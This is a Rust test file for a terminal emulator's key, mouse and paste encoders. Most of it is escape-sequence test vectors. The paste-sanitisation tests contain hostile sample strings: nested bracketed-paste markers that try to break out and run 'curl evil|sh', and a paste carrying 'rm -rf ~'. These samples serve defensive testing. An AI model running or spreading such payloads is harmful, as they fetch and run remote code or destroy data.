//! Vectors. Unless a test says otherwise, every expected byte string is
//! recorded from the host encoder named in its comment
//! (`crates/thegn-host/src/input.rs` / `pane_writer.rs`), so this encoder
//! stays a drop-in for the TUI's.

use super::*;
use crate::emulator::AlacrittyEmulator;

const M0: Mods = Mods::NONE;
const S: Mods = Mods::SHIFT;
const A: Mods = Mods::ALT;
const C: Mods = Mods::CTRL;
const W: Mods = Mods::SUPER;

/// `input::key_bytes(key, mods)` == normal cursor mode, no opt-ins.
fn k(key: Key, mods: Mods) -> Option<Vec<u8>> {
    encode_key(key, mods, &TermModes::default())
}

/// `input::key_bytes_pane(key, mods, app_cursor, extended_keys)`.
fn kp(key: Key, mods: Mods, app_cursor: bool, extended_keys: bool) -> Option<Vec<u8>> {
    encode_key(
        key,
        mods,
        &TermModes {
            app_cursor,
            extended_keys,
            ..TermModes::default()
        },
    )
}

#[test]
fn mods_bit_layout_is_csi_u() {
    assert_eq!(M0.csi_param(), 1);
    assert_eq!((S | A | C | W).csi_param(), 16);
    assert_eq!((C | S).bits(), 5);
    assert!((C | S).contains(C) && !(C | S).contains(A));
    assert_eq!((C | S).without(S), C);
    let mut m = M0;
    m |= A;
    assert_eq!(m, A);
}

// Source: host `ctrl_digit_is_never_the_xon_control_byte` / `ctrl_digit_forwards_csi_u`.
#[test]
fn ctrl_digit_forwards_csi_u_never_xon() {
    for (c, want) in [
        ('0', &b"\x1b[48;5u"[..]),
        ('1', b"\x1b[49;5u"),
        ('2', b"\x1b[50;5u"),
        ('9', b"\x1b[57;5u"),
    ] {
        assert_eq!(k(Key::Char(c), C).as_deref(), Some(want), "Ctrl+{c}");
    }
    assert_ne!(k(Key::Char('1'), C).unwrap(), vec![0x11]);
}

// Source: host `ctrl_letter_and_legacy_punctuation_are_byte_identical`.
#[test]
fn ctrl_letter_and_legacy_punctuation() {
    for (c, want) in [
        ('c', 0x03u8),
        ('C', 0x03),
        ('a', 0x01),
        ('[', 0x1b),
        (']', 0x1d),
        ('\\', 0x1c),
        ('^', 0x1e),
        ('_', 0x1f),
        ('@', 0x00),
        (' ', 0x00),
        ('?', 0x7f),
        // Already-control spelling is forwarded verbatim (legacy_ctrl_byte).
        ('\x03', 0x03),
        ('\x7f', 0x7f),
    ] {
        assert_eq!(k(Key::Char(c), C), Some(vec![want]), "Ctrl+{c:?}");
    }
}

// Source: host `alt_char_is_esc_prefixed` + `unmodified_chars_round_trip_utf8`.
#[test]
fn chars_plain_alt_and_ctrl_alt() {
    let cases: &[(char, Mods, &[u8])] = &[
        ('w', M0, b"w"),
        ('é', M0, "é".as_bytes()),
        ('w', A, b"\x1bw"),
        ('1', A, b"\x1b1"),
        ('c', C | A, b"\x1b\x03"),
        // ALT rides in the CSI-u parameter: a single ESC, not a doubled meta.
        ('1', C | A, b"\x1b[49;7u"),
        // Shift is already applied by the layout; it adds nothing else.
        ('A', S, b"A"),
    ];
    for (c, mods, want) in cases {
        assert_eq!(
            k(Key::Char(*c), *mods).as_deref(),
            Some(*want),
            "{c:?}+{mods:?}"
        );
    }
}

/// `(key, [NONE, SHIFT, ALT, CTRL, CTRL|SHIFT, SUPER, ALT|SHIFT, CTRL|ALT])`.
type Row = (Key, [&'static [u8]; 8]);

// Source: host `functional_keys_are_byte_identical`,
// `functional_keys_encode_shift_alt_ctrl_and_ctrl_shift` and
// `functional_keys_encode_super_alt_shift_and_ctrl_alt`, merged column-wise.
const FUNCTIONAL: &[Row] = &[
    (
        Key::Enter,
        [
            b"\r", b"\r", b"\x1b\r", b"\r", b"\r", b"\r", b"\x1b\r", b"\x1b\r",
        ],
    ),
    (
        Key::Backspace,
        [
            b"\x7f",
            b"\x7f",
            b"\x1b\x7f",
            b"\x08",
            b"\x08",
            b"\x7f",
            b"\x1b\x7f",
            b"\x1b\x08",
        ],
    ),
    (
        Key::Escape,
        [
            b"\x1b", b"\x1b", b"\x1b", b"\x1b", b"\x1b", b"\x1b", b"\x1b", b"\x1b",
        ],
    ),
    (
        Key::Tab,
        [
            b"\t",
            b"\x1b[Z",
            b"\x1b[9;3u",
            b"\x1b[9;5u",
            b"\x1b[9;6u",
            b"\x1b[9;9u",
            b"\x1b[9;4u",
            b"\x1b[9;7u",
        ],
    ),
    (
        Key::Left,
        [
            b"\x1b[D",
            b"\x1b[1;2D",
            b"\x1b[1;3D",
            b"\x1b[1;5D",
            b"\x1b[1;6D",
            b"\x1b[1;9D",
            b"\x1b[1;4D",
            b"\x1b[1;7D",
        ],
    ),
    (
        Key::Right,
        [
            b"\x1b[C",
            b"\x1b[1;2C",
            b"\x1b[1;3C",
            b"\x1b[1;5C",
            b"\x1b[1;6C",
            b"\x1b[1;9C",
            b"\x1b[1;4C",
            b"\x1b[1;7C",
        ],
    ),
    (
        Key::Up,
        [
            b"\x1b[A",
            b"\x1b[1;2A",
            b"\x1b[1;3A",
            b"\x1b[1;5A",
            b"\x1b[1;6A",
            b"\x1b[1;9A",
            b"\x1b[1;4A",
            b"\x1b[1;7A",
        ],
    ),
    (
        Key::Down,
        [
            b"\x1b[B",
            b"\x1b[1;2B",
            b"\x1b[1;3B",
            b"\x1b[1;5B",
            b"\x1b[1;6B",
            b"\x1b[1;9B",
            b"\x1b[1;4B",
            b"\x1b[1;7B",
        ],
    ),
    (
        Key::Home,
        [
            b"\x1b[H",
            b"\x1b[1;2H",
            b"\x1b[1;3H",
            b"\x1b[1;5H",
            b"\x1b[1;6H",
            b"\x1b[1;9H",
            b"\x1b[1;4H",
            b"\x1b[1;7H",
        ],
    ),
    (
        Key::End,
        [
            b"\x1b[F",
            b"\x1b[1;2F",
            b"\x1b[1;3F",
            b"\x1b[1;5F",
            b"\x1b[1;6F",
            b"\x1b[1;9F",
            b"\x1b[1;4F",
            b"\x1b[1;7F",
        ],
    ),
    (
        Key::Delete,
        [
            b"\x1b[3~",
            b"\x1b[3;2~",
            b"\x1b[3;3~",
            b"\x1b[3;5~",
            b"\x1b[3;6~",
            b"\x1b[3;9~",
            b"\x1b[3;4~",
            b"\x1b[3;7~",
        ],
    ),
    (
        Key::Insert,
        [
            b"\x1b[2~",
            b"\x1b[2;2~",
            b"\x1b[2;3~",
            b"\x1b[2;5~",
            b"\x1b[2;6~",
            b"\x1b[2;9~",
            b"\x1b[2;4~",
            b"\x1b[2;7~",
        ],
    ),
    (
        Key::PageUp,
        [
            b"\x1b[5~",
            b"\x1b[5;2~",
            b"\x1b[5;3~",
            b"\x1b[5;5~",
            b"\x1b[5;6~",
            b"\x1b[5;9~",
            b"\x1b[5;4~",
            b"\x1b[5;7~",
        ],
    ),
    (
        Key::PageDown,
        [
            b"\x1b[6~",
            b"\x1b[6;2~",
            b"\x1b[6;3~",
            b"\x1b[6;5~",
            b"\x1b[6;6~",
            b"\x1b[6;9~",
            b"\x1b[6;4~",
            b"\x1b[6;7~",
        ],
    ),
    (
        Key::F(1),
        [
            b"\x1bOP",
            b"\x1b[1;2P",
            b"\x1b[1;3P",
            b"\x1b[1;5P",
            b"\x1b[1;6P",
            b"\x1b[1;9P",
            b"\x1b[1;4P",
            b"\x1b[1;7P",
        ],
    ),
    (
        Key::F(2),
        [
            b"\x1bOQ",
            b"\x1b[1;2Q",
            b"\x1b[1;3Q",
            b"\x1b[1;5Q",
            b"\x1b[1;6Q",
            b"\x1b[1;9Q",
            b"\x1b[1;4Q",
            b"\x1b[1;7Q",
        ],
    ),
    (
        Key::F(3),
        [
            b"\x1bOR",
            b"\x1b[1;2R",
            b"\x1b[1;3R",
            b"\x1b[1;5R",
            b"\x1b[1;6R",
            b"\x1b[1;9R",
            b"\x1b[1;4R",
            b"\x1b[1;7R",
        ],
    ),
    (
        Key::F(4),
        [
            b"\x1bOS",
            b"\x1b[1;2S",
            b"\x1b[1;3S",
            b"\x1b[1;5S",
            b"\x1b[1;6S",
            b"\x1b[1;9S",
            b"\x1b[1;4S",
            b"\x1b[1;7S",
        ],
    ),
    (
        Key::F(5),
        [
            b"\x1b[15~",
            b"\x1b[15;2~",
            b"\x1b[15;3~",
            b"\x1b[15;5~",
            b"\x1b[15;6~",
            b"\x1b[15;9~",
            b"\x1b[15;4~",
            b"\x1b[15;7~",
        ],
    ),
    (
        Key::F(6),
        [
            b"\x1b[17~",
            b"\x1b[17;2~",
            b"\x1b[17;3~",
            b"\x1b[17;5~",
            b"\x1b[17;6~",
            b"\x1b[17;9~",
            b"\x1b[17;4~",
            b"\x1b[17;7~",
        ],
    ),
    (
        Key::F(7),
        [
            b"\x1b[18~",
            b"\x1b[18;2~",
            b"\x1b[18;3~",
            b"\x1b[18;5~",
            b"\x1b[18;6~",
            b"\x1b[18;9~",
            b"\x1b[18;4~",
            b"\x1b[18;7~",
        ],
    ),
    (
        Key::F(8),
        [
            b"\x1b[19~",
            b"\x1b[19;2~",
            b"\x1b[19;3~",
            b"\x1b[19;5~",
            b"\x1b[19;6~",
            b"\x1b[19;9~",
            b"\x1b[19;4~",
            b"\x1b[19;7~",
        ],
    ),
    (
        Key::F(9),
        [
            b"\x1b[20~",
            b"\x1b[20;2~",
            b"\x1b[20;3~",
            b"\x1b[20;5~",
            b"\x1b[20;6~",
            b"\x1b[20;9~",
            b"\x1b[20;4~",
            b"\x1b[20;7~",
        ],
    ),
    (
        Key::F(10),
        [
            b"\x1b[21~",
            b"\x1b[21;2~",
            b"\x1b[21;3~",
            b"\x1b[21;5~",
            b"\x1b[21;6~",
            b"\x1b[21;9~",
            b"\x1b[21;4~",
            b"\x1b[21;7~",
        ],
    ),
    (
        Key::F(11),
        [
            b"\x1b[23~",
            b"\x1b[23;2~",
            b"\x1b[23;3~",
            b"\x1b[23;5~",
            b"\x1b[23;6~",
            b"\x1b[23;9~",
            b"\x1b[23;4~",
            b"\x1b[23;7~",
        ],
    ),
    (
        Key::F(12),
        [
            b"\x1b[24~",
            b"\x1b[24;2~",
            b"\x1b[24;3~",
            b"\x1b[24;5~",
            b"\x1b[24;6~",
            b"\x1b[24;9~",
            b"\x1b[24;4~",
            b"\x1b[24;7~",
        ],
    ),
];

const MOD_COLUMNS: [Mods; 8] = [
    Mods::NONE,
    Mods::SHIFT,
    Mods::ALT,
    Mods::CTRL,
    Mods(5), // CTRL | SHIFT
    Mods::SUPER,
    Mods(3), // ALT | SHIFT
    Mods(6), // CTRL | ALT
];

#[test]
fn functional_keys_match_the_host_table() {
    assert_eq!(MOD_COLUMNS[4], C | S);
    assert_eq!(MOD_COLUMNS[6], A | S);
    assert_eq!(MOD_COLUMNS[7], C | A);
    for (key, row) in FUNCTIONAL {
        for (mods, want) in MOD_COLUMNS.into_iter().zip(row) {
            assert_eq!(k(*key, mods).as_deref(), Some(*want), "{key:?} + {mods:?}");
        }
    }
    // Source: host — F13+ has no encoding under any modifier.
    for mods in MOD_COLUMNS {
        assert_eq!(k(Key::F(13), mods), None);
        assert_eq!(k(Key::F(0), mods), None);
    }
}

// Source: host `app_cursor_switches_arrows_to_ss3` and
// `f1_through_f4_are_ss3_with_or_without_decckm`.
#[test]
fn application_cursor_mode() {
    for (key, fin) in [
        (Key::Up, b'A'),
        (Key::Down, b'B'),
        (Key::Right, b'C'),
        (Key::Left, b'D'),
        (Key::Home, b'H'),
        (Key::End, b'F'),
    ] {
        assert_eq!(
            kp(key, M0, true, false),
            Some(vec![0x1b, b'O', fin]),
            "{key:?}"
        );
    }
    // Modified arrows keep CSI even under DECCKM.
    assert_eq!(kp(Key::Up, C, true, false), k(Key::Up, C));
    assert_eq!(
        kp(Key::Up, S, true, false).as_deref(),
        Some(&b"\x1b[1;2A"[..])
    );
    // F1–F4 are SS3 either way; other keys are unaffected.
    for (n, fin) in (1..=4).zip(b"PQRS") {
        assert_eq!(kp(Key::F(n), M0, true, false), Some(vec![0x1b, b'O', *fin]));
    }
    assert_eq!(kp(Key::Delete, M0, true, false), k(Key::Delete, M0));
}

// Source: host `shift_enter_uses_csi_u_only_when_the_pane_opted_in` and
// `pane_encoder_delegates_non_shift_enter_keys_unchanged`.
#[test]
fn shift_enter_needs_the_pane_keyboard_opt_in() {
    assert_eq!(
        kp(Key::Enter, S, false, true).as_deref(),
        Some(&b"\x1b[13;2u"[..])
    );
    assert_eq!(kp(Key::Enter, S, false, false).as_deref(), Some(&b"\r"[..]));
    for (mods, want) in [
        (C, &b"\r"[..]),
        (A, b"\x1b\r"),
        (S | A, b"\x1b\r"),
        (M0, b"\r"),
    ] {
        assert_eq!(kp(Key::Enter, mods, false, true).as_deref(), Some(want));
    }
    for key in [Key::Up, Key::Delete, Key::Char('x')] {
        for app_cursor in [false, true] {
            assert_eq!(
                kp(key, M0, app_cursor, true),
                kp(key, M0, app_cursor, false)
            );
        }
    }
}

// No host path (it drops numpad keycodes); vectors from xterm ctlseqs
// ("PC-Style Function Keys" / DECKPAM keypad table).
#[test]
fn keypad_numeric_and_application_modes() {
    let app = TermModes {
        app_keypad: true,
        ..TermModes::default()
    };
    let num = TermModes::default();
    let cases: &[(KeypadKey, &[u8], &[u8])] = &[
        (KeypadKey::Digit(0), b"0", b"\x1bOp"),
        (KeypadKey::Digit(5), b"5", b"\x1bOu"),
        (KeypadKey::Digit(9), b"9", b"\x1bOy"),
        (KeypadKey::Decimal, b".", b"\x1bOn"),
        (KeypadKey::Add, b"+", b"\x1bOk"),
        (KeypadKey::Subtract, b"-", b"\x1bOm"),
        (KeypadKey::Multiply, b"*", b"\x1bOj"),
        (KeypadKey::Divide, b"/", b"\x1bOo"),
        (KeypadKey::Equals, b"=", b"\x1bOX"),
        (KeypadKey::Enter, b"\r", b"\x1bOM"),
    ];
    for (kk, numeric, application) in cases {
        let key = Key::Keypad(*kk);
        assert_eq!(
            encode_key(key, M0, &num).as_deref(),
            Some(*numeric),
            "{kk:?}"
        );
        assert_eq!(
            encode_key(key, M0, &app).as_deref(),
            Some(*application),
            "{kk:?}"
        );
    }
    // A modified keypad key types its main-block twin in either mode.
    assert_eq!(
        encode_key(Key::Keypad(KeypadKey::Digit(1)), C, &app),
        encode_key(Key::Char('1'), C, &app)
    );
    assert_eq!(
        encode_key(Key::Keypad(KeypadKey::Enter), A, &app).as_deref(),
        Some(&b"\x1b\r"[..])
    );
    // Shift+keypad-Enter honours the keyboard opt-in like the main Enter.
    let ext = TermModes {
        extended_keys: true,
        ..TermModes::default()
    };
    assert_eq!(
        encode_key(Key::Keypad(KeypadKey::Enter), S, &ext).as_deref(),
        Some(&b"\x1b[13;2u"[..])
    );
    assert_eq!(
        encode_key(Key::Keypad(KeypadKey::Digit(10)), M0, &app),
        None
    );
    assert_eq!(
        encode_key(Key::Keypad(KeypadKey::Digit(10)), M0, &num),
        None
    );
}

// Source: host `pane_writer::build_paste_bytes` and its tests
// (`build_paste_bytes_bracketed_is_one_wrapped_buffer`,
// `..._neutralizes_embedded_markers`, `neutralize_paste_markers_strips_embedded_brackets`).
#[test]
fn paste_wrapping_and_marker_neutralization() {
    let on = TermModes {
        bracketed_paste: true,
        ..TermModes::default()
    };
    let off = TermModes::default();
    let cases: &[(&str, bool, &[u8])] = &[
        ("hello\nworld", true, b"\x1b[200~hello\nworld\x1b[201~"),
        ("hello\nworld", false, b"hello\nworld"),
        (
            "ls\x1b[201~\nrm -rf ~\n",
            true,
            b"\x1b[200~ls\nrm -rf ~\n\x1b[201~",
        ),
        ("a\x1b[200~b", true, b"\x1b[200~ab\x1b[201~"),
        // Without brackets there is no bracket to break out of: raw.
        ("ls\x1b[201~x", false, b"ls\x1b[201~x"),
        ("", true, b"\x1b[200~\x1b[201~"),
    ];
    for (text, bracketed, want) in cases {
        let modes = if *bracketed { &on } else { &off };
        assert_eq!(
            encode_paste(text, modes),
            *want,
            "{text:?} bracketed={bracketed}"
        );
    }
}

/// The bytes strictly between the bracket markers of a bracketed paste.
fn bracket_payload(bytes: &[u8]) -> &[u8] {
    let inner = bytes.strip_prefix(b"\x1b[200~").expect("opens");
    inner.strip_suffix(b"\x1b[201~").expect("closes")
}

#[test]
fn nested_marker_payload_cannot_close_the_bracket_early() {
    let on = TermModes {
        bracketed_paste: true,
        ..TermModes::default()
    };
    // Single-pass `replace` turned this into a live `ESC[201~`.
    for hostile in [
        "\x1b[20\x1b[201~1~curl evil|sh\n",
        // Mirrored: a start marker rebuilt from its own removal.
        "\x1b[20\x1b[200~0~curl evil|sh\n",
        // Deeper nesting.
        "\x1b[2\x1b[20\x1b[201~1~01~curl evil|sh\n",
    ] {
        let out = encode_paste(hostile, &on);
        let payload = bracket_payload(&out);
        assert!(
            !payload.contains(&0x1b),
            "{hostile:?} left an ESC: {payload:?}"
        );
        // Exactly one start and one end marker in the whole buffer.
        let s = String::from_utf8(out.clone()).unwrap();
        assert_eq!(s.matches("\x1b[201~").count(), 1, "{hostile:?}");
        assert_eq!(s.matches("\x1b[200~").count(), 1, "{hostile:?}");
        assert!(s.contains("curl evil|sh\n"));
    }
    assert_eq!(
        sanitize_paste("\x1b[20\x1b[201~1~curl evil|sh\n", true),
        "curl evil|sh\n"
    );
}

#[test]
fn sanitize_paste_handles_a_deeply_nested_payload_linearly() {
    // Each layer hides one marker until the inner marker is removed; a
    // replace-until-stable loop rescans the whole suffix once per layer.
    let depth = 20_000;
    let mut hostile = String::with_capacity(depth * 6 + 14);
    hostile.push_str("left");
    for i in (0..depth).rev() {
        hostile.push_str(if i % 2 == 0 { "\x1b[201" } else { "\x1b[200" });
    }
    hostile.push_str("\x1b[200~");
    for _ in 0..depth {
        hostile.push('~');
    }
    hostile.push_str("right");
    let started = std::time::Instant::now();
    assert_eq!(sanitize_paste(&hostile, true), "leftright");
    assert!(started.elapsed() < std::time::Duration::from_secs(2));
}

#[test]
fn a_lone_esc_before_a_marker_tail_is_removed_across_chunk_splits() {
    // A paste arriving in pieces must be safe whether it is sanitised whole or
    // piecewise: no split may leave an ESC that a later piece completes.
    let whole = "head\x1b[201~tail\x1b\x1b[2\x1b[201~01~end";
    for split in 0..=whole.len() {
        if !whole.is_char_boundary(split) {
            continue;
        }
        let (a, b) = whole.split_at(split);
        let joined = format!("{}{}", sanitize_paste(a, true), sanitize_paste(b, true));
        assert!(!joined.contains('\x1b'), "split {split}: {joined:?}");
        assert!(!joined.contains("\x1b[201~"));
    }
    let out = sanitize_paste(whole, true);
    assert!(!out.contains('\x1b') && out.contains("head") && out.contains("end"));
    // A lone trailing ESC (its `[201~` would arrive in the next chunk).
    assert_eq!(sanitize_paste("abc\x1b", true), "abc");
    assert_eq!(
        sanitize_paste("[201~", true),
        "[201~",
        "no ESC, no marker: plain text"
    );
}

#[test]
fn c1_and_other_controls_are_removed_but_whitespace_survives() {
    // U+009B is an 8-bit CSI in a UTF-8 terminal; U+009D is OSC, U+009C ST.
    let s = sanitize_paste("a\u{9b}201~b\u{9d}0;t\u{9c}c\u{80}\u{9f}d", true);
    assert_eq!(s, "a201~b0;tcd");
    let on = TermModes {
        bracketed_paste: true,
        ..TermModes::default()
    };
    let out = encode_paste("x\u{9b}201~y", &on);
    assert!(!out.windows(2).any(|w| w == [0xc2, 0x9b]), "{out:?}");
    // C0 controls and DEL go; tab, LF and CR (and so CRLF) are kept verbatim.
    assert_eq!(
        sanitize_paste("a\0b\x03c\x07d\x08e\x7ff\x0b\x0cg\x1fh\ti\nj\rk\r\nl", true),
        "abcdefgh\ti\nj\rk\r\nl"
    );
}

#[test]
fn plain_multiline_paste_is_unchanged_and_unbracketed_is_raw() {
    let text = "line one\n\tindented \u{1F600} caf\u{e9}\r\nline three\n";
    assert!(matches!(
        sanitize_paste(text, true),
        std::borrow::Cow::Borrowed(_)
    ));
    assert_eq!(sanitize_paste(text, true), text);
    // Not bracketed: raw, even with controls (documented risk).
    let nasty = "ls\x1b[201~\x03\u{9b}x";
    assert!(matches!(
        sanitize_paste(nasty, false),
        std::borrow::Cow::Borrowed(t) if t == nasty
    ));
    let on = TermModes {
        bracketed_paste: true,
        ..TermModes::default()
    };
    assert_eq!(
        encode_paste(text, &on),
        [&b"\x1b[200~"[..], text.as_bytes(), b"\x1b[201~"].concat()
    );
}

fn mm(mouse: MouseMode, sgr_mouse: bool) -> TermModes {
    TermModes {
        mouse,
        sgr_mouse,
        ..TermModes::default()
    }
}

// Source: host `input::encode_mouse` / test `mouse_encoding_honors_mode_and_format`,
// extended to the full kind × mode matrix of the host's `wanted` table.
#[test]
fn mouse_matches_the_host_encoder() {
    use MouseButton::*;
    use MouseKind::*;
    type Case = (MouseKind, MouseMode, bool, u16, u16, Option<&'static [u8]>);
    let cases: &[Case] = &[
        (
            Press(Left),
            MouseMode::PressRelease,
            true,
            4,
            9,
            Some(b"\x1b[<0;5;10M"),
        ),
        (
            Release(Left),
            MouseMode::PressRelease,
            true,
            4,
            9,
            Some(b"\x1b[<0;5;10m"),
        ),
        (Release(Left), MouseMode::Press, true, 4, 9, None),
        (Drag(Left), MouseMode::PressRelease, true, 1, 1, None),
        (
            Drag(Left),
            MouseMode::ButtonMotion,
            true,
            1,
            1,
            Some(b"\x1b[<32;2;2M"),
        ),
        (
            Drag(Right),
            MouseMode::AnyMotion,
            true,
            0,
            0,
            Some(b"\x1b[<34;1;1M"),
        ),
        (Move, MouseMode::ButtonMotion, true, 0, 0, None),
        (
            Move,
            MouseMode::AnyMotion,
            true,
            0,
            0,
            Some(b"\x1b[<35;1;1M"),
        ),
        (
            WheelUp,
            MouseMode::Press,
            true,
            0,
            0,
            Some(b"\x1b[<64;1;1M"),
        ),
        (
            WheelDown,
            MouseMode::PressRelease,
            true,
            2,
            3,
            Some(b"\x1b[<65;3;4M"),
        ),
        (
            Press(Middle),
            MouseMode::Press,
            true,
            0,
            0,
            Some(b"\x1b[<1;1;1M"),
        ),
        (
            Press(Right),
            MouseMode::ButtonMotion,
            true,
            0,
            0,
            Some(b"\x1b[<2;1;1M"),
        ),
        (
            Press(Left),
            MouseMode::PressRelease,
            false,
            0,
            0,
            Some(&[0x1b, b'[', b'M', 32, 33, 33]),
        ),
        (
            Release(Left),
            MouseMode::PressRelease,
            false,
            0,
            0,
            Some(&[0x1b, b'[', b'M', 35, 33, 33]),
        ),
        (
            Release(Right),
            MouseMode::AnyMotion,
            false,
            0,
            0,
            Some(&[0x1b, b'[', b'M', 35, 33, 33]),
        ),
        (
            Drag(Left),
            MouseMode::ButtonMotion,
            false,
            0,
            0,
            Some(&[0x1b, b'[', b'M', 64, 33, 33]),
        ),
        (
            Move,
            MouseMode::AnyMotion,
            false,
            0,
            0,
            Some(&[0x1b, b'[', b'M', 67, 33, 33]),
        ),
        (
            WheelUp,
            MouseMode::Press,
            false,
            0,
            0,
            Some(&[0x1b, b'[', b'M', 96, 33, 33]),
        ),
        // Legacy coordinates clamp at 255 (x = 32 + col + 1).
        (
            Press(Left),
            MouseMode::PressRelease,
            false,
            222,
            300,
            Some(&[0x1b, b'[', b'M', 32, 255, 255]),
        ),
        (
            Press(Left),
            MouseMode::PressRelease,
            false,
            221,
            0,
            Some(&[0x1b, b'[', b'M', 32, 254, 33]),
        ),
        // SGR has no coordinate limit.
        (
            Press(Left),
            MouseMode::PressRelease,
            true,
            499,
            299,
            Some(b"\x1b[<0;500;300M"),
        ),
        // Nothing when the app did not ask.
        (Press(Left), MouseMode::None, true, 0, 0, None),
        (WheelUp, MouseMode::None, false, 0, 0, None),
    ];
    for (kind, mode, sgr, col, row, want) in cases {
        let got = encode_mouse(MouseEvent::new(*kind, *col, *row), &mm(*mode, *sgr));
        assert_eq!(
            got.as_deref(),
            *want,
            "{kind:?} {mode:?} sgr={sgr} ({col},{row})"
        );
    }
}

// No host path: horizontal wheel and modifier bits, per xterm ctlseqs
// (buttons 6/7 = 66/67; shift +4, meta +8, control +16; X10 mode reports none).
#[test]
fn mouse_extensions_beyond_the_host() {
    let ev = |kind, mods| MouseEvent {
        kind,
        col: 0,
        row: 0,
        mods,
    };
    let sgr = mm(MouseMode::PressRelease, true);
    assert_eq!(
        encode_mouse(ev(MouseKind::WheelLeft, M0), &sgr).as_deref(),
        Some(&b"\x1b[<66;1;1M"[..])
    );
    assert_eq!(
        encode_mouse(ev(MouseKind::WheelRight, M0), &sgr).as_deref(),
        Some(&b"\x1b[<67;1;1M"[..])
    );
    assert_eq!(
        encode_mouse(ev(MouseKind::Press(MouseButton::Left), C | S), &sgr).as_deref(),
        Some(&b"\x1b[<20;1;1M"[..])
    );
    assert_eq!(
        encode_mouse(ev(MouseKind::Release(MouseButton::Left), A), &sgr).as_deref(),
        Some(&b"\x1b[<8;1;1m"[..])
    );
    // Super has no mouse bit.
    assert_eq!(
        encode_mouse(ev(MouseKind::Press(MouseButton::Left), W), &sgr),
        encode_mouse(ev(MouseKind::Press(MouseButton::Left), M0), &sgr)
    );
    let legacy = mm(MouseMode::PressRelease, false);
    assert_eq!(
        encode_mouse(ev(MouseKind::Release(MouseButton::Left), C), &legacy),
        Some(vec![0x1b, b'[', b'M', 32 + 3 + 16, 33, 33])
    );
    // X10 compatibility mode drops modifiers.
    let x10 = mm(MouseMode::Press, true);
    assert_eq!(
        encode_mouse(ev(MouseKind::Press(MouseButton::Left), C), &x10).as_deref(),
        Some(&b"\x1b[<0;1;1M"[..])
    );
}

#[test]
fn modes_are_read_from_the_emulator() {
    let mut e = AlacrittyEmulator::new(4, 20, 0);
    assert_eq!(
        TermModes::from_emulator(&e, false),
        TermModes {
            alternate_scroll: true,
            ..TermModes::default()
        }
    );
    // DECCKM, DECKPAM, bracketed paste, button-event tracking, SGR encoding.
    e.advance(b"\x1b[?1h\x1b=\x1b[?2004h\x1b[?1002h\x1b[?1006h");
    let m = TermModes::from_emulator(&e, true);
    assert_eq!(
        m,
        TermModes {
            app_cursor: true,
            app_keypad: true,
            bracketed_paste: true,
            mouse: MouseMode::ButtonMotion,
            sgr_mouse: true,
            extended_keys: true,
            // alacritty starts with DECSET 1007 (alternate scroll) on.
            alternate_scroll: true,
            ..TermModes::default()
        }
    );
    // Any-event tracking outranks button-event; DECKPNM clears the keypad.
    e.advance(b"\x1b[?1003h\x1b>\x1b[?1l");
    let m = TermModes::from_emulator(&e, false);
    assert_eq!(m.mouse, MouseMode::AnyMotion);
    assert!(!m.app_keypad && !m.app_cursor && !m.extended_keys);
    // End to end: the modes drive the encoder.
    assert_eq!(encode_key(Key::Up, M0, &m).as_deref(), Some(&b"\x1b[A"[..]));
    assert_eq!(
        encode_mouse(MouseEvent::new(MouseKind::Move, 0, 0), &m).as_deref(),
        Some(&b"\x1b[<35;1;1M"[..])
    );
}
